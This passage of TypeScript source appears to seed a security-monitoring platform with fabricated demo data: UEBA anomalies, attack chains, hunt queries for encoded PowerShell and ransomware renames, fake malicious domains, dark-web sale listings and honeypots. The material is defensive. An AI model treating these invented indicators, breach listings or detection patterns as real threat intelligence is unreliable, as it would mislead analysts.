          await db.update(alerts).set({ offenseId: off.id } as any).where(eq(alerts.id, aid));
        }
      }
    }
  }

  // ── BLADE / UEBA: seed user risk profiles + anomalies deterministically ─────
  // The UEBA engine only fires after a 14-day baseline forms, which can't happen
  // in-request, so we seed its output tables so the BLADE/UEBA dashboards light up.
  const profiledUsers = users.slice(0, 8);
  const profileRows = profiledUsers.map((u) => {
    const risk = randInt(15, 98);
    return {
      tenantId, userId: u, username: u, email: `${u}@corp.example`,
      department: pick(["Finance", "Engineering", "Marketing", "IT", "HR", "Sales"]),
      role: pick(["analyst", "engineer", "manager", "contractor", "admin"]),
      riskScore: risk,
      riskLevel: risk >= 80 ? "critical" : risk >= 60 ? "high" : risk >= 35 ? "medium" : "low",
      behaviorBaselineComplete: true,
      baselineStartDate: new Date(now - 30 * DAY), baselineEndDate: new Date(now - DAY),
      lastActivityAt: new Date(now - randInt(0, 6) * 3600000),
      lastAnomalyAt: new Date(now - randInt(0, 24) * 3600000),
      anomalyCount30Days: randInt(0, 12),
      isWatched: risk >= 75,
    };
  });
  const insertedProfiles = rec("ueba_user_profiles", await db.insert(uebaUserProfiles).values(profileRows as any).returning({ id: uebaUserProfiles.id }));

  const anomTypes: Array<[string, string]> = [
    ["impossible_travel", "location"], ["unusual_hours", "timing"], ["excessive_access", "data"],
    ["privilege_escalation", "privilege"], ["data_hoarding", "data"], ["new_device", "access"],
    ["failed_auth_spike", "authentication"], ["lateral_movement", "access"], ["c2_beacon", "access"],
  ];
  const anomalyRows: any[] = [];
  const numAnoms = randInt(14, 22);
  for (let i = 0; i < numAnoms; i++) {
    const [atype, acat] = pick(anomTypes);
    const sev = pick(["critical", "high", "medium", "low"]);
    anomalyRows.push({
      tenantId,
      userProfileId: insertedProfiles.length ? pick(insertedProfiles as { id: string }[]).id : null,
      anomalyType: atype,
      anomalyCategory: acat,
      severity: sev,
      riskContribution: randInt(10, 80),
      description: `BLADE detected ${atype.replace(/_/g, " ")} by ${pick(profiledUsers)} (${sev}).`,
      detectedAt: new Date(now - randInt(0, 2 * DAY)),
      eventTimestamp: new Date(now - randInt(0, 2 * DAY)),
      baselineDeviation: Number((Math.random() * 6 + 2).toFixed(2)),
      sourceIp: chance(0.4) ? pick(badIps) : randIp("10.0.3"),
      actionType: pick(["login", "file_access", "download", "upload", "delete", "share"]),
      status: pick(["new", "investigating", "confirmed"]),
    });
  }
  rec("ueba_anomalies", await db.insert(uebaAnomalies).values(anomalyRows as any).returning({ id: uebaAnomalies.id }));

  log.info("Seeded random activity", {
    logs: entries.length, accepted: enq.accepted, alerts: alertRows.length,
    offenses: offenseCount, iocs: iocRows.length, profiles: profileRows.length, anomalies: anomalyRows.length,
  });
  return { logs: entries.length, alerts: alertRows.length, offenses: offenseCount };
}

/**
 * Supporting telemetry so the security/auth, log-source and asset dashboard
 * modules light up too: login events, security audit events, log ingestion
 * sources and network assets. These live in their own tables (not security_logs)
 * and would otherwise stay empty with only the scenario/random logs.
 */
async function seedSupportingTelemetry(tenantId: string): Promise<void> {
  const now = Date.now();
  const DAY = 24 * 60 * 60 * 1000;
  const users = ["j.smith", "k.harris", "a.patel", "m.jones", "l.chen", "d.garcia", "r.kim", "administrator", "contractor01"];
  const hosts = ["web-prod-01", "db-prod-01", "dc-01", "firewall-edge-01", "vpn-gw-01", "endpoint-finance-12", "fileserver-01", "k8s-node-03", "mail-relay-01"];

  // ── login_events ──────────────────────────────────────────────────────────
  const logins: any[] = [];
  for (let i = 0; i < 80; i++) {
    const success = chance(0.7);
    const suspicious = !success && chance(0.4);
    logins.push({
      tenantId,
      userId: pick(users),
      email: `${pick(users)}@corp.example`,
      ipAddress: success ? randIp("10.0.3") : randExternalIp(),
      userAgent: pick(["Mozilla/5.0 (Windows NT 10.0)", "Mozilla/5.0 (Macintosh)", "curl/8.5.0"]),
      success,
      failureReason: success ? null : pick(["bad_password", "mfa_failed", "account_locked", "unknown_user"]),
      authMethod: pick(["password", "oidc", "saml"]),
      geoLocation: pick(["US-CA", "US-NY", "DE-BE", "BR-SP", "RU-MOW", "NG-LA"]),
      suspicious,
      suspiciousReasons: suspicious ? ["impossible_travel", "new_device"] : null,
      createdAt: new Date(now - randInt(0, 2 * DAY)),
    });
  }
  rec("login_events", await db.insert(loginEvents).values(logins).returning({ id: loginEvents.id }));

  // ── security_audit_events ─────────────────────────────────────────────────
  // Demo audit history is fabricated into the past ONLY while the trail has
  // never been sealed. `security_audit_events` is the one demo table under
  // tamper-evidence (auditSeal.ts): a checkpoint records the transaction-id
  // horizon it was cut at, so a row stamped inside an already-sealed window by a
  // transaction that started afterwards is — correctly — a back-dated write.
  // Seeding demo data onto a live install would otherwise manufacture a tamper
  // finding on an audit trail nobody touched. On a fresh install, which is what
  // demo data is for, there are no checkpoints and the history is written as
  // before.
  const sealedRes: any = await db.execute(sql`SELECT COUNT(*)::int AS c FROM audit_checkpoints`).catch(() => null);
  const trailIsSealed = Number((sealedRes?.rows ?? sealedRes ?? [])[0]?.c ?? 0) > 0;
  const audits: any[] = [];
  const auditTypes: Array<[string, string]> = [
    ["login_success", "low"], ["login_failure", "medium"], ["permission_change", "high"],
    ["config_change", "medium"], ["mfa_enabled", "low"], ["api_key_created", "medium"],
    ["user_created", "low"], ["role_assigned", "medium"], ["failed_access", "high"],
    ["privilege_escalation", "critical"], ["data_export", "high"], ["account_locked", "high"],
  ];
  for (let i = 0; i < 60; i++) {
    const [eventType, severity] = pick(auditTypes);
    audits.push({
      tenantId,
      eventType,
      severity,
      source: pick(["auth", "rbac", "api", "admin-console"]),
      description: `${eventType.replace(/_/g, " ")} by ${pick(users)}`,
      userId: pick(users),
      ipAddress: chance(0.5) ? randIp("10.0.3") : randExternalIp(),
      resourceType: pick(["user", "role", "api_key", "tenant", "rule"]),
      outcome: chance(0.8) ? "success" : "failure",
      ...(trailIsSealed ? {} : { createdAt: new Date(now - randInt(0, 2 * DAY)) }),
    });
  }
  if (trailIsSealed) {
    console.warn("[demo-seeder] audit trail already has tamper-evidence checkpoints — demo audit events are stamped NOW rather than back-dated, so seeding does not read as a back-dated write.");
  }
  rec("security_audit_events", await db.insert(securityAuditEvents).values(audits).returning({ id: securityAuditEvents.id }));

  // ── log_ingestion_sources ─────────────────────────────────────────────────
  const sources = [
    { name: "Palo Alto Firewall", sourceType: "syslog_tcp" as const, parserType: "syslog_rfc5424" as const, port: 5514 },
    { name: "Windows DC Event Forwarder", sourceType: "agent" as const, parserType: "json" as const, port: null },
    { name: "AWS CloudTrail", sourceType: "cloud_api" as const, parserType: "json" as const, port: null },
    { name: "Linux Syslog (RFC3164)", sourceType: "syslog_udp" as const, parserType: "syslog_rfc3164" as const, port: 5514 },
    { name: "Okta System Log", sourceType: "webhook" as const, parserType: "json" as const, port: null },
    { name: "Zeek Sensor", sourceType: "beats" as const, parserType: "json" as const, port: null },
  ];
  const srcRows = sources.map((s, i) => ({
    tenantId,
    name: s.name,
    description: `${s.name} — demo source`,
    sourceType: s.sourceType,
    isEnabled: true,
    listenPort: s.port,
    parserType: s.parserType,
    status: (i === 4 ? "error" : "active") as "active" | "error",
    lastEventAt: new Date(now - randInt(0, 3600000)),
    eventsReceived: randInt(5000, 5_000_000),
    eventsDropped: randInt(0, 200),
    errorMessage: i === 4 ? "TLS handshake failed (demo)" : null,
  }));
  rec("log_ingestion_sources", await db.insert(logIngestionSources).values(srcRows as any).onConflictDoNothing().returning({ id: logIngestionSources.id }));

  // ── network_assets ────────────────────────────────────────────────────────
  const assetRows = hosts.map((h, i) => ({
    tenantId,
    name: h,
    assetType: pick(["server", "workstation", "firewall", "domain_controller", "database"]),
    ipAddress: randIp("10.0." + (i % 3 + 1)),
    hostname: `${h}.corp.example`,
    operatingSystem: pick(["Ubuntu 22.04", "Windows Server 2022", "Windows 11", "RHEL 9"]),
    criticality: pick(["low", "medium", "high", "critical"]),
    status: "active",
    department: pick(["Finance", "Engineering", "IT", "Marketing"]),
    lastSeen: new Date(now - randInt(0, 3600000)),
  }));
  rec("network_assets", await db.insert(networkAssets).values(assetRows as any).onConflictDoNothing().returning({ id: networkAssets.id }));

  // ── attack_chains (SOC command center / attack-chain dashboard) ────────────
  // observedTechniques and predictedNextTactics MUST be arrays of objects (the
  // attack-chains UI reads tech.evidence / pred.defenseRecommendations) — not
  // bare strings, or the page crashes.
  const techMeta: Record<string, { tactic: string; name: string }> = {
    "T1110.001": { tactic: "credential-access", name: "Password Guessing" },
    "T1021.001": { tactic: "lateral-movement", name: "Remote Desktop Protocol" },
    "T1566.001": { tactic: "initial-access", name: "Spearphishing Attachment" },
    "T1059.001": { tactic: "execution", name: "PowerShell" },
    "T1486":     { tactic: "impact", name: "Data Encrypted for Impact" },
    "T1530":     { tactic: "collection", name: "Data from Cloud Storage" },
    "T1052.001": { tactic: "exfiltration", name: "Exfiltration over USB" },
    "T1071.001": { tactic: "command-and-control", name: "Web Protocols" },
  };
  const tacticNames: Record<string, string> = {
    "privilege-escalation": "Privilege Escalation", "persistence": "Persistence",
    "impact": "Impact", "exfiltration": "Exfiltration", "lateral-movement": "Lateral Movement",
  };
  const defensesFor: Record<string, string[]> = {
    "privilege-escalation": ["Enforce least-privilege", "Monitor for token manipulation"],
    "persistence": ["Audit scheduled tasks/services", "Alert on new autoruns"],
    "impact": ["Verify offline backups", "Isolate affected hosts"],
    "exfiltration": ["Enable DLP egress rules", "Throttle large outbound transfers"],
    "lateral-movement": ["Segment the network", "Require MFA for RDP/SSH"],
  };
  const chainDefs = [
    { name: "SSH Brute Force → Lateral Movement", tactics: ["credential-access", "lateral-movement"], techs: ["T1110.001", "T1021.001"], next: ["privilege-escalation", "persistence"], profile: "opportunistic", progress: 40 },
    { name: "Phishing → Ransomware Deployment", tactics: ["initial-access", "execution", "impact"], techs: ["T1566.001", "T1059.001", "T1486"], next: ["impact", "persistence"], profile: "organized_crime", progress: 80 },
    { name: "Insider Data Exfiltration", tactics: ["collection", "exfiltration"], techs: ["T1530", "T1052.001"], next: ["exfiltration"], profile: "insider", progress: 60 },
    { name: "C2 Beacon Cluster", tactics: ["command-and-control"], techs: ["T1071.001"], next: ["lateral-movement", "impact"], profile: "nation_state", progress: 30 },
  ];
  const chainRows = chainDefs.map((c) => {
    const first = new Date(now - randInt(2, 24) * 3600000);
    const last = new Date(now - randInt(0, 2) * 3600000);
    return {
      tenantId,
      chainName: c.name,
      status: pick(["active", "monitoring"]) as "active" | "monitoring",
      confidence: Number((Math.random() * 0.4 + 0.55).toFixed(2)),
      observedTactics: c.tactics,
      observedTechniques: c.techs.map((t) => ({
        tacticId: techMeta[t]?.tactic ?? "execution",
        techniqueId: t,
        techniqueName: techMeta[t]?.name ?? t,
        firstSeen: first.toISOString(),
        lastSeen: last.toISOString(),
        evidence: [`demo:${t}:${randInt(1000, 9999)}`],
      })),
      predictedNextTactics: c.next.map((tac, i) => ({
        tacticId: tac,
        tacticName: tacticNames[tac] ?? tac,
        probability: Math.max(15, 80 - i * 25),
        reasoning: `Common follow-on after ${c.tactics[c.tactics.length - 1]}`,
        defenseRecommendations: defensesFor[tac] ?? ["Review related detections"],
      })),
      sourceIps: [randExternalIp(), randExternalIp()],
      targetAssets: [pick(hosts), pick(hosts)],
      alertIds: [],
      attackerProfile: c.profile as any,
      killChainProgress: c.progress,
      firstObservedAt: first,
      lastActivityAt: last,
    };
  });
  try {
    await ensureAttackChainsTable(); // table is created lazily by the analyzer cycle
    rec("attack_chains", await db.insert(attackChains).values(chainRows as any).onConflictDoNothing().returning({ id: attackChains.id }));
  } catch (e: any) { log.warn(`attack_chains seed skipped: ${e?.message ?? String(e)}`); }

  // ── cases (case management) ────────────────────────────────────────────────
  const caseRows = Array.from({ length: 6 }, (_, i) => {
    const sev = pick(["critical", "high", "medium", "low"]);
    return {
      tenantId,
      title: `${pick(["Investigate", "Triage", "Contain", "Review"]) } ${pick(["ransomware activity", "brute-force source", "insider access", "phishing campaign", "C2 traffic"]) } #${1000 + i}`,
      description: "Demo case generated for evaluation.",
      status: pick(["open", "in_progress", "pending", "resolved"]) as any,
      priority: sev as any,
      severity: sev as any,
      category: pick(["malware", "intrusion", "data_breach", "policy"]),
      tags: ["demo"],
      evidenceCount: randInt(0, 8),
      activityCount: randInt(1, 15),
    };
  });
  try { rec("cases", await db.insert(cases).values(caseRows as any).onConflictDoNothing().returning({ id: cases.id })); }
  catch (e: any) { log.warn(`cases seed skipped: ${e?.message ?? String(e)}`); }

  // ── saved hunts + saved searches (threat hunting) ──────────────────────────
  // Queries key on REAL parsed-log tokens so they return hits on live ingested
  // data (verified via the REAL ExQL parser + REAL parsers in
  // tests/demo-seeder-rules-fire-on-real-logs.test.ts). Earlier versions led with
  // a bare category word ("authentication" / "process_execution" / "file_system"):
  // ExQL treats an unrecognized leading bareword as a MESSAGE keyword search, so
  // those queries compiled to `message contains "process_execution"` etc. — a
  // token no real log message ever carries → they could never fire on real data
  // (only "network" routed anywhere, and it routed to the ASSETS source, not logs).
  const huntDefs = [
    { name: "Failed logins then success from same IP", query: "category:authentication message:\"Failed\" | stats count by sourceIp | where count > 10" },
    { name: "Rare outbound ports", query: "category:firewall | where port not in (80,443,53) | stats count by destinationIp" },
    { name: "Encoded PowerShell", query: "search message contains \"powershell\" | search message contains \"-enc\"" },
    { name: "Mass file rename (ransomware)", query: "search message contains \".locked\" | stats count by source" },
  ];
  try {
    rec("saved_hunts", await db.insert(savedHunts).values(huntDefs.map((h) => ({
      tenantId, name: h.name, description: "Demo hunt", query: h.query,
      tags: ["demo"], lastRunAt: new Date(now - randInt(1, 48) * 3600000), lastRunCount: randInt(0, 50), isActive: true,
    })) as any).onConflictDoNothing().returning({ id: savedHunts.id }));
    rec("saved_searches", await db.insert(savedSearches).values(huntDefs.map((h) => ({
      tenantId, name: h.name, query: h.query, description: "Demo saved search",
      tags: ["demo"], runCount: randInt(1, 30), lastRunAt: new Date(now - randInt(1, 48) * 3600000), lastRunResults: randInt(0, 200),
    })) as any).onConflictDoNothing().returning({ id: savedSearches.id }));
  } catch (e: any) { log.warn(`hunts/searches seed skipped: ${e?.message ?? String(e)}`); }

  log.info("Seeded supporting telemetry", {
    logins: logins.length, audits: audits.length, sources: srcRows.length, assets: assetRows.length,
    chains: chainRows.length, cases: caseRows.length, hunts: huntDefs.length,
  });
}

/**
 * FIM (file-integrity) and SCA (compliance-sca) security_logs.
 *
 * The compliance page's FIM and SCA tabs query GET /api/logs/management with
 * component=file-integrity / component=compliance-sca, which filters
 * security_logs by `source` (ilike). We also set `category` to the same value
 * (the task spec references it) so both filter paths light up. Recent
 * timestamps (last 24h) keep them inside the default time range.
 */
async function seedFimScaLogs(tenantId: string): Promise<void> {
  const now = Date.now();
  const HOUR = 60 * 60 * 1000;
  const hosts = ["web-prod-01", "db-prod-01", "dc-01", "fileserver-01", "endpoint-finance-12", "k8s-node-03"];
  const logs: any[] = [];

  const fimFiles = [
    "/etc/passwd", "/etc/shadow", "/etc/ssh/sshd_config", "/etc/hosts",
    "/usr/bin/sudo", "/bin/bash", "/etc/crontab", "C:\\Windows\\System32\\drivers\\etc\\hosts",
    "/etc/pam.d/common-auth", "/var/www/html/index.php",
  ];
  for (let i = 0; i < 12; i++) {
    const changeType = pick(["modified", "created", "permissions changed", "deleted", "ownership changed"]);
    const suspicious = chance(0.35);
    logs.push({
      tenantId,
      timestamp: new Date(now - randInt(0, 23) * HOUR - randInt(0, 59) * 60000),
      source: "file-integrity",
      level: suspicious ? "warn" : "info",
      category: "file_integrity",
      message: `FIM: ${fimFiles[i % fimFiles.length]} ${changeType} on ${pick(hosts)}${suspicious ? " (unexpected change)" : ""}`,
      user: pick(["root", "administrator", "svc_backup", "j.smith"]),
      threatScore: suspicious ? randInt(5, 8) : randInt(0, 2),
      eventType: "file_integrity_change",
    });
  }

  const scaChecks: Array<[string, string, boolean]> = [
    ["CIS 1.1.1", "Ensure mounting of cramfs filesystems is disabled", true],
    ["CIS 5.2.5", "Ensure SSH root login is disabled", false],
    ["CIS 1.4.1", "Ensure permissions on bootloader config are configured", true],
    ["CIS 5.3.1", "Ensure password creation requirements are configured", false],
    ["CIS 4.1.3", "Ensure changes to system administration scope are collected", true],
    ["CIS 2.2.1", "Ensure time synchronization is in use", true],
    ["CIS 5.4.4", "Ensure default user umask is 027 or more restrictive", false],
    ["CIS 3.5.1", "Ensure firewall rules exist for all open ports", true],
  ];
  for (let i = 0; i < 14; i++) {
    const [checkId, title, passed] = scaChecks[i % scaChecks.length];
    logs.push({
      tenantId,
      timestamp: new Date(now - randInt(0, 23) * HOUR - randInt(0, 59) * 60000),
      source: "compliance-sca",
      level: passed ? "info" : "warn",
      category: "compliance_sca",
      message: `SCA ${checkId} [${passed ? "PASS" : "FAIL"}] ${title} on ${pick(hosts)}`,
      threatScore: passed ? 0 : randInt(3, 6),
      eventType: "sca_check",
    });
  }

  rec("security_logs", await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id }));
  log.info("Seeded FIM/SCA logs", { count: logs.length });
}

/**
 * Feature-page tables that the seeder never populated, leaving each page empty
 * after "Load Demo Data". Every insert sets tenantId to the seed tenant and
 * uses recent timestamps. Each block is independently try/caught so a single
 * missing table (some are created lazily by their engine's init) never fails
 * the whole seed.
 */
async function seedFeatureTables(tenantId: string): Promise<void> {
  const now = Date.now();
  const DAY = 24 * 60 * 60 * 1000;
  const HOUR = 60 * 60 * 1000;
  const hosts = ["web-prod-01", "db-prod-01", "dc-01", "firewall-edge-01", "vpn-gw-01", "endpoint-finance-12", "fileserver-01", "k8s-node-03", "mail-relay-01"];
  const users_ = ["j.smith", "k.harris", "a.patel", "m.jones", "l.chen", "d.garcia", "administrator"];
  const recentTs = () => new Date(now - randInt(0, 2 * DAY));

  // A tenant user is needed for NOT-NULL createdBy columns.
  let seedUserId: string | null = null;
  try {
    const [u] = await db.select({ id: users.id }).from(users).where(eq(users.tenantId, tenantId)).limit(1);
    seedUserId = u?.id ?? null;
  } catch { /* users table always exists, but be safe */ }

  // ── vulnerability_findings (vulnerabilities page) ───────────────────────────
  try {
    const vulnDefs = [
      { vuln: "CVE-2024-3094", pkg: "xz-utils", eco: "Ubuntu:22.04", sev: "critical" as const, cvss: 10.0, fixed: "5.6.1-1", summary: "Malicious backdoor in xz/liblzma affecting SSH" },
      { vuln: "CVE-2021-44228", pkg: "log4j-core", eco: "Maven", sev: "critical" as const, cvss: 10.0, fixed: "2.17.1", summary: "Log4Shell remote code execution via JNDI lookup" },
      { vuln: "CVE-2023-38545", pkg: "curl", eco: "Ubuntu:22.04", sev: "high" as const, cvss: 7.5, fixed: "8.4.0", summary: "SOCKS5 heap buffer overflow in libcurl" },
      { vuln: "CVE-2024-21626", pkg: "runc", eco: "Go", sev: "high" as const, cvss: 8.6, fixed: "1.1.12", summary: "Container escape via leaked file descriptor" },
      { vuln: "CVE-2023-4863", pkg: "libwebp", eco: "Ubuntu:22.04", sev: "high" as const, cvss: 8.8, fixed: "1.3.2", summary: "Heap buffer overflow in WebP image decoding" },
      { vuln: "CVE-2022-3602", pkg: "openssl", eco: "Ubuntu:22.04", sev: "medium" as const, cvss: 6.5, fixed: "3.0.7", summary: "X.509 email address buffer overflow" },
      { vuln: "GHSA-jfh8-c2jp-5v3q", pkg: "lodash", eco: "npm", sev: "medium" as const, cvss: 5.3, fixed: "4.17.21", summary: "Prototype pollution in lodash" },
      { vuln: "CVE-2023-45853", pkg: "zlib", eco: "Ubuntu:22.04", sev: "low" as const, cvss: 3.9, fixed: "1.3.dfsg-3", summary: "Integer overflow in MiniZip" },
    ];
    const vulnRows = vulnDefs.map((v) => ({
      tenantId,
      hostname: `${pick(hosts)}.corp.example`,
      source: v.eco === "npm" || v.eco === "Maven" || v.eco === "Go" ? "osv-dep" : "osv",
      vulnId: v.vuln,
      cveIds: v.vuln.startsWith("CVE") ? [v.vuln] : [],
      packageName: v.pkg,
      packageEcosystem: v.eco,
      packageVersion: `${randInt(1, 9)}.${randInt(0, 20)}.${randInt(0, 30)}`,
      severity: v.sev,
      cvssScore: v.cvss,
      summary: v.summary,
      fixedIn: v.fixed,
      status: chance(0.75) ? "active" as const : "resolved" as const,
      firstSeen: new Date(now - randInt(1, 20) * DAY),
      lastSeen: recentTs(),
    }));
    rec("vulnerability_findings", await db.insert(vulnerabilityFindings).values(vulnRows).onConflictDoNothing().returning({ id: vulnerabilityFindings.id }));
    log.info("Seeded vulnerability findings", { count: vulnRows.length });
  } catch (e: any) { log.warn(`vulnerability_findings seed skipped: ${e?.message ?? String(e)}`); }

  // ── entity_profiles (+ entity_sightings) (entity-profiling page) ────────────
  try {
    const entityDefs: Array<{ type: any; value: string; risk: number }> = [
      { type: "ip_address", value: randExternalIp(), risk: 88 },
      { type: "ip_address", value: randExternalIp(), risk: 65 },
      { type: "domain", value: "k3rb3ros.ru", risk: 92 },
      { type: "domain", value: "paypa1-secure.com", risk: 74 },
      { type: "file_hash", value: randHex(64), risk: 81 },
      { type: "email", value: "billing@dropbox-share-files.net", risk: 58 },
      { type: "user_account", value: "contractor01", risk: 46 },
      { type: "hostname", value: "endpoint-finance-12", risk: 33 },
    ];
    const levelFor = (r: number) => r >= 80 ? "critical" as const : r >= 60 ? "high" as const : r >= 35 ? "medium" as const : r >= 15 ? "low" as const : "info" as const;
    const profileRows = entityDefs.map((e) => ({
      tenantId,
      entityType: e.type,
      normalizedValue: e.value,
      displayName: e.value,
      riskScore: e.risk,
      riskLevel: levelFor(e.risk),
      confidence: randInt(60, 98),
      totalSightings: randInt(2, 25),
      sourceSummary: { ioc_entries: randInt(0, 5), security_logs: randInt(1, 20), ueba_anomalies: randInt(0, 3) },
      tags: ["demo", pick(["c2", "phishing", "scanner", "insider"])],
      firstSeen: new Date(now - randInt(1, 14) * DAY),
      lastSeen: recentTs(),
      status: chance(0.6) ? "active" as const : pick(["watchlisted", "resolved"]) as any,
    }));
    const insertedEntities = rec("entity_profiles", await db.insert(entityProfiles).values(profileRows)
      .onConflictDoNothing().returning({ id: entityProfiles.id }));
    if (insertedEntities.length > 0) {
      const sightingSources = ["ioc_entry", "security_log", "ueba_anomaly", "ai_insight", "offense_artifact"] as const;
      const sightingRows: any[] = [];
      for (const ent of insertedEntities) {
        const n = randInt(2, 4);
        for (let i = 0; i < n; i++) {
          sightingRows.push({
            entityProfileId: ent.id,
            tenantId,
            sourceType: pick(sightingSources as unknown as string[]),
            sourceField: pick(["sourceIp", "destinationIp", "domain", "hash", "user"]),
            context: `Observed in demo telemetry on ${pick(hosts)}`,
            confidence: randInt(40, 95),
            severity: pick(["critical", "high", "medium", "low", "info"]),
            seenAt: recentTs(),
          });
        }
      }
      rec("entity_sightings", await db.insert(entitySightings).values(sightingRows).returning({ id: entitySightings.id }));
      log.info("Seeded entity profiles + sightings", { profiles: insertedEntities.length, sightings: sightingRows.length });
    }
  } catch (e: any) { log.warn(`entity_profiles seed skipped: ${e?.message ?? String(e)}`); }

  // ── attack_paths (+ nodes, edges) (attack-path page) ────────────────────────
  try {
    const pathDefs = [
      { name: "External Foothold → Domain Admin", type: "privilege_escalation", sev: "critical", phases: ["initial-access", "credential-access", "lateral-movement", "privilege-escalation"] },
      { name: "Phishing → Ransomware Deployment", type: "ransomware", sev: "critical", phases: ["initial-access", "execution", "impact"] },
      { name: "Insider Data Staging → Exfiltration", type: "data_exfiltration", sev: "high", phases: ["collection", "exfiltration"] },
      { name: "VPN Compromise → Lateral Movement", type: "lateral_movement", sev: "high", phases: ["initial-access", "lateral-movement"] },
      { name: "Web Exploit → Persistence", type: "apt", sev: "medium", phases: ["initial-access", "persistence"] },
    ];
    for (const pd of pathDefs) {
      const start = new Date(now - randInt(2, 24) * HOUR);
      const end = new Date(now - randInt(0, 2) * HOUR);
      const [path] = await db.insert(attackPaths).values({
        tenantId,
        name: pd.name,
        description: `Demo attack path: ${pd.name}. Reconstructed from correlated demo telemetry.`,
        attackType: pd.type,
        severity: pd.sev,
        confidence: Number((Math.random() * 0.35 + 0.6).toFixed(2)),
        startTime: start,
        endTime: end,
        isActive: chance(0.7),
        affectedAssets: [pick(hosts), pick(hosts)],
        killChainPhases: pd.phases,
        generatedBy: "correlation",
        lastAnalyzedAt: end,
      }).returning({ id: attackPaths.id });
      if (!path) continue;

      const nodeSpecs = [
        { nodeType: "network", nodeLabel: "Internet", ipAddress: randExternalIp(), compromised: true, risk: 90 },
        { nodeType: "host", nodeLabel: pick(hosts), hostname: `${pick(hosts)}.corp.example`, compromised: true, risk: 75 },
        { nodeType: "credential", nodeLabel: pick(users_), username: pick(users_), compromised: true, risk: 68 },
        { nodeType: "host", nodeLabel: "dc-01", hostname: "dc-01.corp.example", compromised: chance(0.5), risk: 95 },
      ];
      const insertedNodes = await db.insert(attackPathNodes).values(
        nodeSpecs.map((n, i) => ({
          attackPathId: path.id,
          nodeType: n.nodeType,
          nodeLabel: n.nodeLabel,
          ipAddress: (n as any).ipAddress ?? null,
          hostname: (n as any).hostname ?? null,
          username: (n as any).username ?? null,
          isCompromised: n.compromised,
          compromisedAt: n.compromised ? new Date(now - randInt(1, 20) * HOUR) : null,
          riskScore: n.risk,
          mitreTechniques: [pick(["T1078", "T1021.001", "T1059.001", "T1110.001", "T1486"])],
          positionX: i * 200,
          positionY: (i % 2) * 120,
        }))
      ).returning({ id: attackPathNodes.id });

      const edgeTypes = ["network_connection", "credential_theft", "lateral_movement", "privilege_escalation"] as const;
      const edgeRows: any[] = [];
      for (let i = 0; i < insertedNodes.length - 1; i++) {
        edgeRows.push({
          attackPathId: path.id,
          sourceNodeId: insertedNodes[i].id,
          targetNodeId: insertedNodes[i + 1].id,
          edgeType: edgeTypes[i % edgeTypes.length],
          edgeLabel: edgeTypes[i % edgeTypes.length].replace(/_/g, " "),
          timestamp: new Date(now - randInt(1, 20) * HOUR),
          technique: pick(["T1078", "T1021.001", "T1003", "T1548"]),
          tactic: pick(["lateral-movement", "credential-access", "privilege-escalation"]),
          confidence: Number((Math.random() * 0.35 + 0.6).toFixed(2)),
        });
      }
      if (edgeRows.length > 0) await db.insert(attackPathEdges).values(edgeRows);
      await db.update(attackPaths).set({ totalNodes: insertedNodes.length, totalEdges: edgeRows.length }).where(eq(attackPaths.id, path.id));
    }
    log.info("Seeded attack paths", { count: pathDefs.length });
  } catch (e: any) { log.warn(`attack_paths seed skipped: ${e?.message ?? String(e)}`); }

  // ── dark_web_mentions + credential_breaches (dark-web-monitoring page) ───────
  try {
    const mentionDefs = [
      { mt: "credential", st: "marketplace", src: "BreachForums", content: "Selling 12,400 corp.example employee credentials (fresh dump)", tl: "critical" },
      { mt: "data_sale", st: "forum", src: "Exploit.in", content: "Database access to corp.example CRM offered for 4 BTC", tl: "critical" },
      { mt: "brand", st: "paste_site", src: "Pastebin", content: "corp.example internal VPN configs leaked", tl: "high" },
      { mt: "executive", st: "chat", src: "Telegram/DarkMarket", content: "CEO j.smith@corp.example PII circulating", tl: "high" },
      { mt: "domain", st: "forum", src: "RaidForums", content: "Phishing kit targeting corp.example login portal", tl: "medium" },
      { mt: "credential", st: "marketplace", src: "Genesis Market", content: "Bot with corp.example session cookies for sale", tl: "high" },
    ];
    const mentionRows = mentionDefs.map((m) => ({
      tenantId,
      mentionType: m.mt,
      sourceType: m.st,
      sourceName: m.src,
      sourceUrl: `http://${randHex(16)}.onion/thread/${randInt(1000, 9999)}`,
      content: m.content,
      matchedKeywords: ["corp.example", pick(["credentials", "database", "VPN", "PII"])],
      threatLevel: m.tl,
      discoveredAt: recentTs(),
      status: pick(["new", "reviewing", "confirmed"]),
    }));
    rec("dark_web_mentions", await db.insert(darkWebMentions).values(mentionRows as any).returning({ id: darkWebMentions.id }));

    const breachSources = ["Collection #1", "LinkedIn 2021", "Dropbox 2012", "Adobe 2013", "MOVEit 2023", "Ticketmaster 2024"];
    const breachRows = breachSources.map((bs) => {
      const pwd = chance(0.7);
      return {
        tenantId,
        domainId: null,
        emailHash: randHex(64),
        breachSource: bs,
        breachDate: new Date(now - randInt(30, 900) * DAY),
        discoveredAt: recentTs(),
        dataTypesExposed: ["email", ...(pwd ? ["password"] : []), ...(chance(0.4) ? ["phone"] : [])],
        passwordIncluded: pwd,
        passwordStrength: pwd ? pick(["weak", "medium", "strong"]) : null,
        severity: pwd ? pick(["critical", "high"]) : pick(["medium", "low"]),
        status: pick(["new", "notified", "investigating"]),
      };
    });
    rec("credential_breaches", await db.insert(credentialBreaches).values(breachRows as any).onConflictDoNothing().returning({ id: credentialBreaches.id }));
    log.info("Seeded dark web mentions + credential breaches", { mentions: mentionRows.length, breaches: breachRows.length });
  } catch (e: any) { log.warn(`dark_web/credential_breaches seed skipped: ${e?.message ?? String(e)}`); }

  // ── honeypots (deception page) ──────────────────────────────────────────────
  try {
    const hpDefs = [
      { name: "Fake Admin Portal", type: "fake_login" as const, path: "/admin/login", sev: "critical" as const },
      { name: "Honey Token AWS Key", type: "honey_token" as const, token: `AKIA${randHex(16).toUpperCase()}`, sev: "critical" as const },
      { name: "Canary Financials Doc", type: "canary_file" as const, path: "/shared/finance/2025_salaries.xlsx", sev: "high" as const },
      { name: "Decoy SSH Service", type: "fake_service" as const, path: null, sev: "high" as const },
      { name: "Fake API Endpoint", type: "http_endpoint" as const, path: "/api/internal/debug", sev: "medium" as const },
      { name: "DNS Sinkhole Trap", type: "dns_sinkhole" as const, path: null, sev: "high" as const },
    ];
    const hpRows = hpDefs.map((h) => {
      const triggered = chance(0.5);
      return {
        tenantId,
        name: h.name,
        description: `Demo ${h.type.replace(/_/g, " ")} honeypot`,
        honeypotType: h.type,
        path: (h as any).path ?? null,
        tokenValue: (h as any).token ?? null,
        isActive: true,
        triggerCount: triggered ? randInt(1, 8) : 0,
